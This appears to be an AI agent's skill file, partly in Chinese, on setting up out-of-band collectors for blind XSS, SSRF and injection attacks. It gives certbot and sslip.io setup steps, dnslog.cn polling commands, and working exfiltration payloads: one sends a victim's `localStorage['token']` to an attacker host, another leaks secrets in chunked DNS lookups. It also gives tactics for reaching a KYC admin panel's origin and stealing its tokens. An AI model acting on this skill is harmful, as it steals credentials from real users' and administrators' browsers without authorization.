---
name: oob-beacon-collector
aliases: ["有没有平台能看回连", "盲打怎么确认打中了", "浏览器外带的数据在哪收", "回连记录去哪看"]
description: Use when you need OOB callbacks from a browser. 口语：有没有现成平台能接住并看回连记录
---

# OOB Beacon Collector

Class: receiving out-of-band interaction — stored/reflected XSS beacons, blind SSRF, blind command injection, blind SQLi HTTP/DNS callbacks. The goal is a channel you can trust, so that "no hit" reliably means "no trigger".

## Rule 1 — the collector MUST be HTTPS

An XSS payload rendered on an HTTPS origin cannot reach an `http://` collector. The browser blocks the request as mixed content, silently, before it leaves the machine. You get zero hits and misread it as "the payload never executed".

Triage order when a planted payload yields nothing:

1. prove execution page-side first (DOM mutation, visible text change, `document.title` change)
2. if JS demonstrably ran and still no hit arrived → the channel is broken, not the payload

Never point a beacon at plain HTTP from an HTTPS context, and do not assume a public webhook bin gives you HTTPS control you actually exercised.

**Reachability cuts both ways.** The collector must be reachable *from the victim's network*, not merely from yours. A public bin that loads instantly in your browser can be unreachable from a mainland-China host, and the failure — zero callbacks — is indistinguishable from a payload that never fired. When the victim is CN-side, host the collector on your own public IP with an `sslip.io` cert (Rule 2) instead of trusting a third-party bin, and say which collector you used when reporting a null result.

## Rule 2 — no domain? `<ip>.sslip.io` is a real hostname

sslip.io resolves any subdomain containing an IP back to that IP. So `<public-ip>.sslip.io` is a publicly resolvable name pointing at your own box, and Let's Encrypt will issue a real cert for it.

```
# port 80 must be free for the http-01 challenge
certbot certonly --standalone -d <public-ip>.sslip.io \
  --agree-tos -m you@example.com --non-interactive
# certs land in /etc/letsencrypt/live/<public-ip>.sslip.io/{fullchain,privkey}.pem
```

If nginx already owns 80, use `--webroot -w <root>` instead of `--standalone` — the `--nginx` plugin is often not installed even when nginx is. **Check for a collector a previous case already provisioned before issuing anything**: `ls /etc/letsencrypt/live/ | grep sslip` and `nginx -T | grep -B4 -A10 'sslip.io'`. An existing vhost proxying `/<ip>.sslip.io` to `127.0.0.1:8899` with a live LE cert is done work — reuse it and just start the collector process. Serve the collector itself on 443 with that cert — `scripts/https_collector.py` is a self-contained implementation.

## Rule 2b — no box, no cert: DNS OOB through dnslog.cn

When the record's network is mainland China and no collector can be stood up in time, DNS is the one channel that survives both the blocking and the mixed-content rule — it never carries HTTP. dnslog.cn is CN-side, needs no account and no certificate.

- `curl -s -c ck http://www.dnslog.cn/getdomain.php` returns a per-session subdomain (`<id>.dnslog.cn`); `curl -s -b ck http://www.dnslog.cn/getrecords.php` returns the lookups seen so far (`[]` until a hit).
- Encode the secret with **base32 or hex, not base64**: DNS is case-insensitive in transit and resolvers may lowercase labels, so a case-sensitive encoding does not round-trip; `+`, `/`, `=` are also illegal in a label. `btoa(x).replace(/[^a-zA-Z0-9]/g,'')` looks like a fix but is not — it keeps mixed case, so every uppercase letter returns lowercased and the value is destroyed.
- Fire one lookup per ≤50-char chunk so every label stays under the 63-char limit, and prefix the chunk index so the pieces reassemble in order: `new Image().src='http://'+i+'-'+b.slice(i*50,(i+1)*50)+'.<id>.dnslog.cn'`.
- Poll `getrecords.php` on a timer and correlate by the index prefix.
- Report which collector carried a null result: "no DNS record" is a true negative, while "no webhook hit" may only mean the webhook host was unreachable from the record's network.

## Rule 3 — harness the collector so every beacon shape works

- answer `OPTIONS` and send `Access-Control-Allow-Origin: *` on every method; without CORS a `fetch` beacon is blocked even when same-scheme
- serve a 1x1 GIF on a `.gif` / `/pixel` path so `<img src>` beacons fire without a broken-image icon
- accept both GET (query string) and POST (body): `<img>` only issues GET, `fetch` can do either
- log method, path, full headers, body, source IP and timestamp, append-only, one JSON object per line — and log `X-Forwarded-For`/`X-Real-IP` separately from the socket IP
- **Short fields (varchar(255)) budget ~240 bytes of payload.** `location='https://<host>/?t='+encodeURIComponent(localStorage['token'])` fits, and a top-level navigation is not governed by CSP `connect-src`/`img-src` and needs no CORS — in tiny fields it beats `fetch` and `new Image`.

## Rule 4 — prove the channel before arming payloads

Host the payload, open it in a real headless browser, confirm the collector log grows. Only then plant it for the victim. A broken channel is indistinguishable from a payload that never fired, and you will burn rounds blaming the injection point.

After (re)starting a collector, curl a path that only the new process serves before declaring it live — a stale process can still hold the port and answer 404 to everything you expect.

## Rule 5 — separate scanner noise from victim hits

A public IP is scanned continuously. Classify by source: `zgrab`, `masscan`, cloud VPS ranges (DigitalOcean/AWS/Hetzner) hitting bare `GET /` are scanners. A genuine record hit carries a path your payload emits (`/probe_open`, `/pixel`), a browser UA, and usually a Referer.

**Behind your own nginx, every hit logs as `127.0.0.1`.** With `proxy_pass http://127.0.0.1:8899` the collector only ever sees the proxy, so the record's client IP is lost unless the vhost forwards it: set `proxy_set_header X-Real-IP $remote_addr; proxy_set_header X-Forwarded-For $proxy_add_x_forwarded_for;` and log both headers. Never filter or dismiss hits by logged IP in this setup — the record's browser appears as a normal desktop Chrome UA carrying `Referer: https://<target-origin>/`, while scanners hit bare paths with `zgrab`/`masscan`-style UAs and an empty Referer. The Referer is the strongest single classifier: a hit whose Referer is the admin panel's origin proves both that the panel rendered the payload and that the panel's browser can reach your collector — that one line is enough to arm the follow-up payloads on the same channel.

## Pitfalls

- **Stored payloads pin the collector host as of injection.** Every row already in the target's DB carries the old URL; switching collector (third-party bin → own IP → sslip.io, or http → https, or port change) orphans all of them and they will never fire. Settle the final HTTPS endpoint *before* the first shot, and count only rows injected after the last host change.
- Changing the collector's port does not help. The browser checks the scheme, not the port — HTTPS page → HTTP endpoint is blocked on any port.
- If the payload must run in the *admin panel's* origin (to read its localStorage or call its APIs), hosting it on your own domain is useless — cross-origin. For that you need the payload stored in a field the admin panel renders as HTML (`v-html`, `innerHTML`, or an iframe preview of an image URL).
- **A hit from an image-URL field proves rendering, not script execution.** The tell is the hit path: if the only request is the exact URL you stored in the field (e.g. `/kyc/front.png`), the field was rendered as an escaped `src` and no script ran — no token will ever arrive. Script execution arrives as a path your own code built, with the stolen value in the query. Confirm the reviewer really opened the record from its state flip (pending → approved), then move the injection to a rich-text field.
- `<img src>` beacons survive CSP less often than you expect; if the target sets `img-src`, prefer a same-origin stored injection.
- Bind explicitly to `0.0.0.0` and verify external reachability from outside your own box — `curl http://<public-ip>:<port>/` from the same host proves nothing about inbound filtering.

---

## 脚本清单

本卡自带 1 个脚本（`scripts/` 目录），全部可 `-h` / `--help` 查看参数。

| 文件 | 用途 |
|---|---|
| `https_collector.py` | HTTPS OOB collector. Receives XSS / SSRF / blind-injection beacons. |

```bash
cd /root/.hermes/skills/oob-beacon-collector/scripts
for f in *.py *.sh; do [ -e "$f" ] || continue; echo "=== $f"; head -3 "$f" | sed -n "/^#/p" | head -2; done
```
